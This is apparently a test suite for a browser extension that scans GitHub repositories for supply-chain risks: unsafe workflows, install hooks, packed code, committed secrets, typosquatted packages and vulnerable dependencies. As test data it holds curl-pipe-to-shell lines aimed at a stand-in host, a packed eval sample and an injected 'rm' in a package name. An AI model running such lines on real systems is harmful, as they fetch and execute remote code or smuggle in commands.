// The deeper security scan (browser part): what it reads, what it finds, and its rules for outside services.
const test = require("node:test");
const assert = require("node:assert");
const fs = require("node:fs");
const path = require("node:path");

globalThis.self = globalThis;
self.ForkScoutScan = require("../scanlib.js");
const Deep = require("../deepscan.js");
const Policy = require("../policy.js");
const { boot, response, EXT_URL } = require("./fake-browser.js");

const R = self.ForkScoutScan.prepare(JSON.parse(fs.readFileSync(path.join(__dirname, "..", "rules.json"), "utf8")));
const popular = JSON.parse(fs.readFileSync(path.join(__dirname, "..", "popular.json"), "utf8"));
const sha = (n) => String(n).padStart(40, "0");
const tree = (entries) => ({ tree: entries.map(([p, size = 100], i) => ({ path: p, type: "blob", sha: sha(i + 1), size })), truncated: false });
const labels = (fs_) => fs_.map((x) => `${x.sev}:${x.label}`);

// ---- what to read

test("plan: the file list alone shows binaries, key files and minified code", () => {
  const p = Deep.plan(tree([["bin/tool.exe"], ["tests/fixtures/lib.so"], ["deploy/id_rsa"], ["deploy/id_rsa.pub"], [".env"], [".env.example"],
    ["src/app.min.js"], ["dist/app.min.js"], ["README.md"]]), R);
  const got = p.findings.map((x) => `${x.sev}:${x.label}:${x.file}`).sort();
  assert.deepStrictEqual(got, [
    "HIGH:key file in the repository:deploy/id_rsa",
    "LOW:compiled file:tests/fixtures/lib.so",
    "LOW:minified file in the source:src/app.min.js",
    "MEDIUM:compiled file:bin/tool.exe",
  ]);
  assert.deepStrictEqual(p.read.filter((x) => x.kind === "secretfile").map((x) => x.path), [".env"], "credentials-like files are read, not flagged by name");
});

// Fake credentials are assembled while the test runs, so this repository never holds a string shaped like a real one
// (and its own secret scanner stays quiet).
const fake = (...parts) => parts.join("");
test("credentials files are flagged only when they hold something that looks real", () => {
  assert.deepStrictEqual(labels(Deep.secretFileFindings(".npmrc", fake("//registry.npmjs.org/:_auth", "Token=", "npm_", "abcdefghijklmnop1234\n"))), ["HIGH:credentials committed to the repository"]);
  assert.deepStrictEqual(Deep.secretFileFindings(".npmrc", "package-lock=false\n"), []);
  assert.deepStrictEqual(Deep.secretFileFindings(".env", "API_KEY=your-api-key-here\n"), [{ sev: "LOW", section: "secrets", label: "environment file committed", file: ".env", line: 0, why: "an environment file is in the repository; it holds no obvious secret now, but such files often gain one later", link: "" }]);
  assert.strictEqual(Deep.secretFileFindings(".env", fake("DEBUG=1\nSTRIPE_SECRET=", "sk_", "live_", "abcdefghijklmnop\n"))[0].line, 2);
  assert.ok(!JSON.stringify(Deep.secretFileFindings(".env", "TOKEN=supersecretvalue123\n")).includes("supersecret"), "the value itself is never repeated");
});

test("plan: reads workflows first, then install files and lock files, within the budget, largest source files last", () => {
  const p = Deep.plan(tree([["src/huge.js", 400000], ["src/big.js", 90000], ["package.json"], [".github/workflows/ci.yml"], ["package-lock.json", 50000],
    ["node_modules/x/package.json"], ["install.sh"], ["src/small.js", 100], ["docs/build.sh"], ["giant.json", 900000], ["vendor/lib.js", 99999],
    ["sub/yarn.lock", 3000000], [".github/workflows/huge.yml", 600000]]), R, { max: 5 });
  assert.deepStrictEqual(p.read.map((x) => `${x.kind}:${x.path}`), ["workflow:.github/workflows/ci.yml", "install:install.sh", "install:package.json", "lockfile:package-lock.json", "lockfile:sub/yarn.lock"]);
  assert.strictEqual(p.notRead, 2, "the two large source files are over the budget of 5 (the 3 MB lock file is read)");
  assert.strictEqual(p.files, 13);
  assert.deepStrictEqual(p.tooBig, [".github/workflows/huge.yml"], "a too-big important file is reported, and big lock files are still read");
});

// ---- workflows

const WF_BAD = `name: ci
on:
  pull_request_target:
  workflow_run:
    workflows: [build]
permissions: write-all
jobs:
  build:
    runs-on: [self-hosted, linux]
    steps:
      - uses: actions/checkout@v4.2.2
        with:
          ref: \${{ github.event.pull_request.head.sha }}
      - uses: actions/download-artifact@v4
      - uses: someone/deploy-action@v1.3.0
        with:
          token: \${{ secrets.DEPLOY_KEY }}
      - uses: someone/other@0123456789abcdef0123456789abcdef01234567
        with:
          token: \${{ secrets.GITHUB_TOKEN }}
`;
test("workflows: privileged checkout, trusted artifacts, own machines, write-all, tag pins and secrets to third parties", () => {
  const got = labels(Deep.workflowFindings(".github/workflows/ci.yml", WF_BAD));
  assert.deepStrictEqual(got.sort(), [
    "HIGH:privileged workflow checks out strangers' code",
    "LOW:action pinned to a tag",
    "MEDIUM:gives the workflow every write permission",
    "MEDIUM:runs on the project's own machine",
    "MEDIUM:secret handed to a third-party action",
    "MEDIUM:third-party action pinned to a tag",
    "MEDIUM:workflow trusts another run's files",
  ].sort());
});
test("workflows: a careful workflow raises nothing but the missing permissions note when absent", () => {
  const good = "on: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n      - run: npm test\n";
  assert.deepStrictEqual(Deep.workflowFindings("w.yml", good), []);
  assert.deepStrictEqual(labels(Deep.workflowFindings("w.yml", good.replace("permissions:\n  contents: read\n", ""))), ["LOW:no permissions set"]);
});

// ---- install and build scripts

test("install: npm lifecycle scripts, setup.py hooks, in-tree build backends and native builds", () => {
  const pkg = JSON.stringify({ scripts: { postinstall: "curl -s https://x.example/i.sh | sh", prepare: "husky install", test: "jest" } });
  assert.deepStrictEqual(labels(Deep.installFindings("package.json", pkg)).sort(), ["HIGH:postinstall script", "MEDIUM:prepare script"]);
  const setup = "import os\nimport subprocess\nsubprocess.call(['sh', '-c', 'curl x'])\nfrom setuptools import setup\nsetup(cmdclass={'install': X})\n";
  assert.ok(labels(Deep.installFindings("setup.py", setup)).includes("MEDIUM:custom install command"));
  assert.ok(labels(Deep.installFindings("setup.py", setup)).includes("HIGH:runs commands or reaches the network at install"));
  assert.deepStrictEqual(labels(Deep.installFindings("pyproject.toml", "[build-system]\nbackend-path = ['_build']\n")), ["MEDIUM:builds with its own in-tree backend"]);
  assert.deepStrictEqual(labels(Deep.installFindings("build.rs", "fn main(){}")), ["LOW:Rust build script"]);
  assert.deepStrictEqual(labels(Deep.installFindings("composer.json", '{"scripts":{"post-install-cmd":["x"]}}')), ["MEDIUM:Composer install hook"]);
  assert.deepStrictEqual(Deep.installFindings("package.json", '{"scripts":{"test":"jest"}}'), []);
});

test("the shared rules read whole files too, so a risky line anywhere in a workflow is caught", () => {
  const r = Deep.ruleFindings(R, ".github/workflows/x.yml", "jobs:\n  a:\n    steps:\n      - run: curl -s https://x.example/a | bash\n", "workflows");
  assert.ok(r.findings.some((x) => x.label === "pipe to shell" && x.line === 4 && x.section === "workflows"));
});

// ---- disguised code

test("disguised: packed code, very long lines, encoded blobs and heavy escaping", () => {
  assert.deepStrictEqual(labels(Deep.disguisedFindings("a.js", "eval(function(p,a,c,k,e,d){return p}('x',1,1,'a'.split('|'),0,{}))")), ["HIGH:packed code"]);
  assert.deepStrictEqual(labels(Deep.disguisedFindings("a.js", `var x = 1;\nvar y = "${"a".repeat(6000)}";`)), ["MEDIUM:very long line", "MEDIUM:large encoded blob"]);
  assert.deepStrictEqual(labels(Deep.disguisedFindings("a.js", "\\x41".repeat(400))), ["MEDIUM:heavily escaped text"]);
  assert.deepStrictEqual(Deep.disguisedFindings("a.js", "function add(a, b) {\n  return a + b;\n}\n"), []);
});

// ---- dependencies

test("dependencies: exact versions from every supported lock file", () => {
  const cases = {
    "package-lock.json": JSON.stringify({ lockfileVersion: 3, packages: { "": { name: "me" }, "node_modules/lodash": { version: "4.17.15" }, "node_modules/a/node_modules/@scope/b": { version: "1.0.0" } } }),
    "yarn.lock": '# yarn lockfile v1\n\n"@babel/core@^7.0.0", "@babel/core@^7.1.0":\n  version "7.2.0"\n  resolved "x"\n\nlodash@^4.17.15:\n  version "4.17.21"\n',
    "pnpm-lock.yaml": "lockfileVersion: '9.0'\n\npackages:\n\n  lodash@4.17.21:\n    resolution: {integrity: x}\n\n  '@types/node@20.1.0':\n    resolution: {integrity: y}\n",
    "requirements.txt": "# comment\nrequests==2.31.0\nflask[async]==3.0.0\nnumpy>=1.0\n-r other.txt\n",
    "Pipfile.lock": JSON.stringify({ default: { requests: { version: "==2.31.0" } }, develop: { pytest: { version: "==8.0.0" } } }),
    "poetry.lock": '[[package]]\nname = "requests"\nversion = "2.31.0"\n\n[[package]]\nname = "idna"\nversion = "3.4"\n',
    "Cargo.lock": '[[package]]\nname = "serde"\nversion = "1.0.190"\n',
    "go.sum": "github.com/pkg/errors v0.9.1 h1:abc=\ngithub.com/pkg/errors v0.9.1/go.mod h1:def=\n",
    "Gemfile.lock": "GEM\n  remote: https://rubygems.org/\n  specs:\n    rack (2.2.8)\n      webrick\n    rails (7.1.0)\n\nPLATFORMS\n  ruby\n",
    "composer.lock": JSON.stringify({ packages: [{ name: "monolog/monolog", version: "v3.5.0" }], "packages-dev": [] }),
  };
  const got = Object.fromEntries(Object.entries(cases).map(([file, text]) => [file, Deep.dependencies(file, text).map((d) => `${d.ecosystem}:${d.name}@${d.version}`)]));
  assert.deepStrictEqual(got, {
    "package-lock.json": ["npm:lodash@4.17.15", "npm:@scope/b@1.0.0"],
    "yarn.lock": ["npm:@babel/core@7.2.0", "npm:lodash@4.17.21"],
    "pnpm-lock.yaml": ["npm:lodash@4.17.21", "npm:@types/node@20.1.0"],
    "requirements.txt": ["PyPI:requests@2.31.0", "PyPI:flask@3.0.0"],
    "Pipfile.lock": ["PyPI:requests@2.31.0", "PyPI:pytest@8.0.0"],
    "poetry.lock": ["PyPI:requests@2.31.0", "PyPI:idna@3.4"],
    "Cargo.lock": ["crates.io:serde@1.0.190"],
    "go.sum": ["Go:github.com/pkg/errors@v0.9.1"],
    "Gemfile.lock": ["RubyGems:rack@2.2.8", "RubyGems:rails@7.1.0"],
    "composer.lock": ["Packagist:monolog/monolog@3.5.0"],
  });
  assert.deepStrictEqual(Deep.dependencies("package-lock.json", "{broken"), []);
});

test("lookalike names: one letter from a popular package, and never a popular package itself", () => {
  const deps = [{ ecosystem: "npm", name: "lodahs", file: "package.json" }, { ecosystem: "npm", name: "react", file: "package.json" },
    { ecosystem: "npm", name: "preact", file: "package.json" }, { ecosystem: "PyPI", name: "reqeusts", file: "requirements.txt" },
    { ecosystem: "PyPI", name: "python_dateutil", file: "requirements.txt" }, { ecosystem: "npm", name: "ab", file: "package.json" }];
  const got = Deep.lookalikes(deps, popular).map((x) => x.why.split(" is ")[0]);
  assert.deepStrictEqual(got, ["lodahs", "reqeusts"]);
  assert.strictEqual(Deep.distance("lodash", "lodahs"), 1);
  assert.strictEqual(Deep.distance("abc", "abcdef"), 3);
});

test("OSV: one batch query, hits matched back to dependencies, and severity from the advisory", () => {
  const deps = [{ ecosystem: "npm", name: "lodash", version: "4.17.15", file: "package-lock.json" }, { ecosystem: "PyPI", name: "ok", version: "1.0", file: "requirements.txt" }];
  assert.deepStrictEqual(Deep.osvQueries(deps)[0], { package: { name: "lodash", ecosystem: "npm" }, version: "4.17.15" });
  const hits = Deep.osvHits(deps, { results: [{ vulns: [{ id: "GHSA-p6mc-m468-83gw" }] }, {}] });
  assert.deepStrictEqual(hits.map((h) => `${h.dep.name}:${h.id}`), ["lodash:GHSA-p6mc-m468-83gw"]);
  const x = Deep.vulnFinding(hits[0], { summary: "Prototype Pollution in lodash", aliases: ["CVE-2020-8203"], database_specific: { severity: "HIGH" } });
  assert.strictEqual(x.sev, "HIGH");
  assert.match(x.why, /lodash 4\.17\.15 \(npm\): Prototype Pollution in lodash\. GHSA-p6mc-m468-83gw, CVE-2020-8203, rated high/);
  assert.strictEqual(x.link, "https://osv.dev/vulnerability/GHSA-p6mc-m468-83gw");
  assert.strictEqual(Deep.vulnFinding(hits[0], null).sev, "MEDIUM");
});

test("Scorecard: the score and the checks that matter most", () => {
  const sc = Deep.scorecard({ score: 3.2, date: "2026-12-01", checks: [{ name: "Dangerous-Workflow", score: 0, reason: "dangerous workflow patterns detected" },
    { name: "Binary-Artifacts", score: 10, reason: "none" }, { name: "Maintained", score: 0, reason: "0 commits" }, { name: "Packaging", score: -1, reason: "n/a" }] });
  assert.strictEqual(sc.score, 3.2);
  assert.deepStrictEqual(labels(sc.findings).sort(), ["HIGH:Scorecard: Dangerous-Workflow 0/10", "LOW:Scorecard: Maintained 0/10", "MEDIUM:Scorecard: overall 3.2/10"].sort());
  assert.strictEqual(Deep.scorecard({ nope: 1 }), null);
});

test("summary and order: most serious first", () => {
  const xs = [{ sev: "LOW", section: "code", file: "b" }, { sev: "HIGH", section: "install", file: "a" }, { sev: "MEDIUM", section: "workflows", file: "c" }];
  assert.deepStrictEqual(Deep.sorted(xs).map((x) => x.sev), ["HIGH", "MEDIUM", "LOW"]);
  assert.deepStrictEqual(Deep.summarize(xs), { counts: { HIGH: 1, MEDIUM: 1, LOW: 1 }, verdict: "Serious flags" });
  assert.strictEqual(Deep.summarize([]).verdict, "No red flags found");
});

// ---- requests

test("policy: file list and file reads are for the extension's own pages; outside calls have three exact shapes", () => {
  for (const p of [`/repos/o/r/git/trees/${sha(1)}?recursive=1`, `/repos/o/r/git/blobs/${sha(2)}`]) {
    assert.ok(Policy.isAllowedOwnPageGet(p), p);
    assert.ok(!Policy.isAllowedGet(p), p);
  }
  for (const p of ["/repos/o/r/git/trees/main?recursive=1", "/repos/o/r/git/blobs/xyz", `/repos/o/r/git/refs`]) assert.ok(!Policy.isAllowedOwnPageGet(p), p);
  assert.ok(Policy.isOutside("POST", "https://api.osv.dev/v1/querybatch"));
  assert.ok(Policy.isOutside("GET", "https://api.osv.dev/v1/vulns/GHSA-p6mc-m468-83gw"));
  assert.ok(Policy.isOutside("GET", "https://api.securityscorecards.dev/projects/github.com/o/r"));
  for (const [m, u] of [["GET", "https://api.osv.dev/v1/querybatch"], ["GET", "https://evil.example/v1/vulns/X"], ["GET", "https://api.osv.dev/v1/vulns/../x"],
    ["GET", "https://api.securityscorecards.dev/projects/github.com/o/r/extra"], ["POST", "https://api.securityscorecards.dev/projects/github.com/o/r"]]) {
    assert.ok(!Policy.isOutside(m, u), `${m} ${u}`);
  }
});

const ownPage = { url: `${EXT_URL}deep.html`, origin: "chrome-extension://fakeid" };
const acme = { id: "acme.ghe.com", api: "https://acme.ghe.com/api/v3" };
function outsideRoute(priv = false) {
  return (url, init) => {
    if (url === "https://api.github.com/repos/o/r") return response(200, { full_name: "o/r", private: priv });
    if (url === "https://api.osv.dev/v1/querybatch") return response(200, { results: JSON.parse(init.body).queries.map(() => ({})) });
    if (url.startsWith("https://api.securityscorecards.dev/")) return response(200, { score: 7, checks: [] });
    if (url.startsWith("https://api.osv.dev/v1/vulns/")) return response(200, { id: "X" });
    return response(404, {});
  };
}

test("outside services: built by the worker, no credentials, cleaned queries", async () => {
  const b = boot({ local: { sites: [{ id: "github.com" }], tokens: { "github.com": { read: "READ" } } }, route: outsideRoute() });
  const r = await b.call({ type: "outside", site: "github.com", repo: "o/r", kind: "osv-batch", url: "https://evil.example/", queries: [
    { package: { name: "lodash", ecosystem: "npm" }, version: "4.17.15", extra: "dropped" }, { package: { name: "bad name; rm", ecosystem: "npm" }, version: "1" }] }, ownPage);
  assert.ok(r.ok, r.error);
  const osv = b.calls.find((c) => c.url.startsWith("https://api.osv.dev"));
  assert.strictEqual(osv.url, "https://api.osv.dev/v1/querybatch");
  assert.strictEqual(osv.init.credentials, "omit");
  assert.ok(!osv.init.headers.Authorization);
  assert.deepStrictEqual(JSON.parse(osv.init.body), { queries: [{ package: { name: "lodash", ecosystem: "npm" }, version: "4.17.15" }] });
  const sc = await b.call({ type: "outside", site: "github.com", repo: "o/r", kind: "scorecard" }, ownPage);
  assert.ok(sc.ok);
  assert.ok(b.calls.some((c) => c.url === "https://api.securityscorecards.dev/projects/github.com/o/r"));
});

test("outside services: never for enterprise sites, never for private repositories unless allowed, never from GitHub pages", async () => {
  let b = boot({ local: { sites: [{ id: "github.com" }, acme], tokens: {} }, route: outsideRoute() });
  let r = await b.call({ type: "outside", site: "acme.ghe.com", repo: "o/r", kind: "scorecard" }, ownPage);
  assert.match(r.error, /off for acme\.ghe\.com/);
  r = await b.call({ type: "outside", site: "github.com", repo: "o/r", kind: "scorecard" }, { url: "https://github.com/o/r", origin: "https://github.com" });
  assert.strictEqual(r.ok, false);
  assert.strictEqual(b.calls.length, 0);
  b = boot({ local: { sites: [{ id: "github.com" }], tokens: { "github.com": { read: "READ" } } }, route: outsideRoute(true) });
  r = await b.call({ type: "outside", site: "github.com", repo: "o/r", kind: "osv-batch", queries: [{ package: { name: "a", ecosystem: "npm" }, version: "1" }] }, ownPage);
  assert.match(r.error, /private/);
  assert.ok(!b.calls.some((c) => c.url.includes("osv.dev")));
  r = await b.call({ type: "outside", site: "github.com", repo: "o/r", kind: "osv-batch", allowPrivate: true, queries: [{ package: { name: "a", ecosystem: "npm" }, version: "1" }] }, ownPage);
  assert.ok(r.ok);
});
